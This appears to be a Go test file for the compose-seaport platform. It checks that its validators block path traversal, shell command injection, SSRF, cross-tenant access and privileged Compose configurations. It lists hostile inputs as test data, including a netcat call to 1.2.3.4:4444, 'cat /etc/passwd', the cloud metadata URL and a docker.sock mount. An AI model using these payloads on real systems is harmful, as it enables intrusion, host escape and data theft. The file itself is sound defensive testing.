package security_test

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/kingpac-dev/compose-seaport/internal/agent/securefs"
	"github.com/kingpac-dev/compose-seaport/internal/controlplane/auth"
	"github.com/kingpac-dev/compose-seaport/internal/controlplane/config"
	"github.com/kingpac-dev/compose-seaport/internal/controlplane/db"
	"github.com/kingpac-dev/compose-seaport/pkg/security"
	"github.com/kingpac-dev/compose-seaport/pkg/types"
)

func TestCWE22PathTraversalBlocked(t *testing.T) {
	root := t.TempDir()
	outsideFile := filepath.Join(root, "secret_outside.txt")
	if err := os.WriteFile(outsideFile, []byte("TOP_SECRET"), 0o600); err != nil {
		t.Fatal(err)
	}

	stacksDir := filepath.Join(root, "stacks")
	mgr, err := securefs.NewManager(stacksDir)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := mgr.WriteStackFiles("demo", "web", types.StackFiles{
		ComposeFilename: "compose.yaml",
		ComposeYAML:     "services:\n  app:\n    image: nginx:alpine\n",
	}); err != nil {
		t.Fatal(err)
	}

	// 1. Project & stack name traversal payloads (must be rejected on Read, Write, Delete)
	evilNames := []string{
		"..",
		"../etc",
		`..\etc`,
		"%2e%2e%2fetc",
		"valid/../escape",
		"valid\x00null",
		"UPPERCASE",
		"-leading-dash",
		"has spaces",
		"semi;colon",
		"$(whoami)",
	}
	for _, name := range evilNames {
		if _, _, err := mgr.ReadStackFiles(name, "web"); err == nil {
			t.Errorf("ReadStackFiles allowed evil project name %q", name)
		}
		if _, _, err := mgr.ReadStackFiles("demo", name); err == nil {
			t.Errorf("ReadStackFiles allowed evil stack name %q", name)
		}
		if _, err := mgr.WriteStackFiles("demo", name, types.StackFiles{ComposeFilename: "compose.yaml", ComposeYAML: "services:{}"}); err == nil {
			t.Errorf("WriteStackFiles allowed evil stack name %q", name)
		}
		if err := mgr.DeleteStackFiles("demo", name, false); err == nil {
			t.Errorf("DeleteStackFiles allowed evil stack name %q", name)
		}
	}

	// 2. Direct os.OpenRoot file traversal & allowlist checks
	sfs, err := security.NewSafeStackFS(filepath.Join(stacksDir, "demo", "web"))
	if err != nil {
		t.Fatal(err)
	}
	badFilenames := []string{
		"../secret_outside.txt",
		"../../secret_outside.txt",
		`..\..\secret_outside.txt`,
		"%2e%2e%2fcompose.yaml",
		"/etc/passwd",
		"evil.sh",
		"compose.yaml\x00.txt",
	}
	for _, bf := range badFilenames {
		if _, err := sfs.ReadFile(bf); err == nil {
			t.Errorf("SafeStackFS.ReadFile allowed %q", bf)
		}
		if err := sfs.WriteFileAtomic(bf, []byte("pwn")); err == nil {
			t.Errorf("SafeStackFS.WriteFileAtomic allowed %q", bf)
		}
		if err := sfs.DeleteFile(bf); err == nil {
			t.Errorf("SafeStackFS.DeleteFile allowed %q", bf)
		}
	}

	// 3. Symlink escape inside stack root (skipped only if OS denies symlink creation without elevation)
	symPath := filepath.Join(stacksDir, "demo", "web", "compose.yml")
	if err := os.Symlink(outsideFile, symPath); err == nil {
		if data, rerr := sfs.ReadFile("compose.yml"); rerr == nil && strings.Contains(string(data), "TOP_SECRET") {
			t.Fatalf("CRITICAL: os.OpenRoot allowed symlink escape reading outside file!")
		}
	} else {
		t.Logf("symlink test skipped on this host privilege level: %v", err)
	}
}

func TestCWE78CommandInjectionAndBindMountDenylist(t *testing.T) {
	injections := []string{
		"web; id",
		"web && cat /etc/passwd",
		"web | nc 1.2.3.4 4444",
		"web`whoami`",
		"$(touch /tmp/pwn)",
	}
	for _, inj := range injections {
		if err := security.ValidateName("service", inj); err == nil {
			t.Errorf("ValidateName failed to block injection payload %q", inj)
		}
	}

	deniedMounts := []string{"/", "/etc", "/etc/passwd", "/proc", "/sys/fs/cgroup", "/dev", "/boot", "/root/.ssh", "/var/run/docker.sock"}
	for _, m := range deniedMounts {
		if err := security.ValidateBindMounts([]string{m}, false); err == nil {
			t.Errorf("ValidateBindMounts failed to deny %q for non-superadmin", m)
		}
		if err := security.ValidateBindMounts([]string{m}, true); err != nil {
			t.Errorf("ValidateBindMounts unexpectedly denied %q for superadmin: %v", m, err)
		}
	}
	if err := security.ValidateBindMounts([]string{"./data", "pg_data"}, false); err != nil {
		t.Errorf("ValidateBindMounts rejected safe relative/named volumes: %v", err)
	}
}

func TestSSRFGuardAndSecretRedaction(t *testing.T) {
	blocked := []string{
		"http://127.0.0.1:2019/load",
		"http://169.254.169.254/latest/meta-data/",
		"http://10.0.0.5:9000",
		"http://172.16.0.2/hook",
		"http://192.168.1.50/hook",
		"http://localhost:8080/hook",
		"file:///etc/passwd",
	}
	for _, u := range blocked {
		if err := security.ValidateExternalURL(u, false); err == nil {
			t.Errorf("SSRF guard failed to block %q", u)
		}
	}
	if err := security.ValidateExternalURL("https://hooks.slack.com/services/T00/B00/XXX", false); err != nil {
		t.Errorf("SSRF guard blocked valid external webhook: %v", err)
	}

	redactor := security.NewSecretRedactor("sk_live_supersecret123", "dbpass_xyz987")
	out := redactor.Redact("connecting with key=sk_live_supersecret123 and pass=dbpass_xyz987")
	if strings.Contains(out, "sk_live_supersecret123") || strings.Contains(out, "dbpass_xyz987") {
		t.Fatalf("SecretRedactor leaked secret: %s", out)
	}
}

func TestCWE639CrossTenantIDORBlocked(t *testing.T) {
	ctx := context.Background()
	store, err := db.Open(ctx, "sqlite", ":memory:")
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()

	cfg := &config.Config{JWTSecret: []byte("test-secret-32-bytes-minimum-key!")}
	authSvc, err := auth.NewService(store, cfg)
	if err != nil {
		t.Fatal(err)
	}

	orgA := &types.Organization{Name: "Org A", Slug: "org-a"}
	orgB := &types.Organization{Name: "Org B", Slug: "org-b"}
	if err := store.CreateOrganization(ctx, orgA); err != nil {
		t.Fatal(err)
	}
	if err := store.CreateOrganization(ctx, orgB); err != nil {
		t.Fatal(err)
	}
	projA := &types.Project{OrgID: orgA.ID, Name: "Proj A", Slug: "proj-a"}
	projB := &types.Project{OrgID: orgB.ID, Name: "Proj B", Slug: "proj-b"}
	_ = store.CreateProject(ctx, projA)
	_ = store.CreateProject(ctx, projB)
	envA := &types.Environment{ProjectID: projA.ID, Name: "prod", Slug: "prod"}
	envB := &types.Environment{ProjectID: projB.ID, Name: "prod", Slug: "prod"}
	_ = store.CreateEnvironment(ctx, envA)
	_ = store.CreateEnvironment(ctx, envB)

	nodeB := &types.Node{ID: "node-b", OrgID: orgB.ID, Name: "node-b", Role: "runtime", Status: "online"}
	_ = store.UpsertNode(ctx, nodeB)
	stackB := &types.Stack{ID: "stack-b", EnvID: envB.ID, NodeID: nodeB.ID, Name: "billing", ProjectSlug: "proj-b", DiskPath: "/opt/stacks/proj-b/billing", Status: "running"}
	_ = store.UpsertStack(ctx, stackB)

	alice := &db.User{Email: "alice@orga.test", DisplayName: "Alice", PasswordHash: "x", IsSuperAdmin: false}
	_ = store.CreateUser(ctx, alice)
	_ = store.UpsertRoleBinding(ctx, &db.RoleBinding{
		UserID:    alice.ID,
		OrgID:     orgA.ID,
		ProjectID: "*",
		EnvID:     "*",
		Role:      "org_admin",
	})
	if err := authSvc.RBAC.Reload(ctx); err != nil {
		t.Fatal(err)
	}

	aliceClaims := &auth.Claims{UserID: alice.ID, Email: alice.Email, IsSuperAdmin: false}
	allowedOwn := authSvc.RBAC.Enforce(aliceClaims, orgA.ID, projA.ID, envA.ID, "stack/x", "read")
	if !allowedOwn {
		t.Fatalf("Alice should be allowed in Org A")
	}
	allowedCross, _, err := authSvc.RBAC.AuthorizeStack(ctx, aliceClaims, stackB.ID, "read")
	if err != nil {
		t.Fatal(err)
	}
	if allowedCross {
		t.Fatalf("CRITICAL IDOR (CWE-639): Alice from Org A was authorized to access Stack B in Org B!")
	}
}

func TestRelativeDotDotBindMountAndComposeSecurity(t *testing.T) {
	traversalMounts := []string{
		"../etc/passwd:/mnt/p:ro",
		"./safe/../../etc/shadow:/mnt/s",
		`..\secret:/app/sec`,
	}
	for _, m := range traversalMounts {
		if err := security.ValidateBindMounts([]string{m}, false); err == nil {
			t.Errorf("ValidateBindMounts failed to block relative .. traversal %q", m)
		}
	}

	riskyCompose := `services:
  pwn:
    image: alpine:3.20
    privileged: true
    network_mode: host
    volumes:
      - ../escape:/host
      - /var/run/docker.sock:/var/run/docker.sock
`
	risks, err := security.ExtractComposeSecurityRisks(riskyCompose)
	if err != nil {
		t.Fatalf("ExtractComposeSecurityRisks failed: %v", err)
	}
	if len(risks.PrivilegedServices) == 0 {
		t.Fatalf("expected privileged service detected in %+v", risks)
	}
	if err := security.ValidateComposeSecurity(riskyCompose, false); err == nil {
		t.Fatalf("expected non-superadmin ValidateComposeSecurity to reject privileged/host/bind mount bypass")
	}
	if err := security.ValidateComposeSecurity(riskyCompose, true); err != nil {
		t.Fatalf("superadmin should be allowed explicit privileged compose, got: %v", err)
	}
}

func TestSecretRedactorLongestFirstAndExternalURL(t *testing.T) {
	redactor := security.NewSecretRedactor("secret", "secret_longer_token")
	out := redactor.Redact("token=secret_longer_token short=secret")
	if strings.Contains(out, "_longer_token") || strings.Contains(out, "secret") {
		t.Fatalf("expected longest-first redaction to scrub entire token without partial leak, got: %q", out)
	}

	if err := security.ValidateExternalURL("http://nonexistent.invalid.example/hook", false); err == nil {
		t.Fatalf("expected ValidateExternalURL to fail closed on unresolvable host")
	}
}

// Docker Compose resolves ${VAR} in stack files from its process environment, so the control plane's own secrets
// must be removed before the compose runner is started.
func TestComposeRunnerNeverInheritsControlPlaneSecrets(t *testing.T) {
	got := security.ScrubControlPlaneEnv([]string{
		"PATH=/usr/bin", "SEAPORT_MASTER_KEK=kek", "SEAPORT_JWT_SECRET=jwt", "SEAPORT_DB_DSN=postgres://u:p@h/db",
		"seaport_admin_password=pw", "RESTIC_PASSWORD=repo", "DOCKER_HOST=tcp://engine:2375",
	})
	if strings.Join(got, ",") != "PATH=/usr/bin,DOCKER_HOST=tcp://engine:2375" {
		t.Fatalf("control plane secrets leaked to the compose runner: %v", got)
	}
}
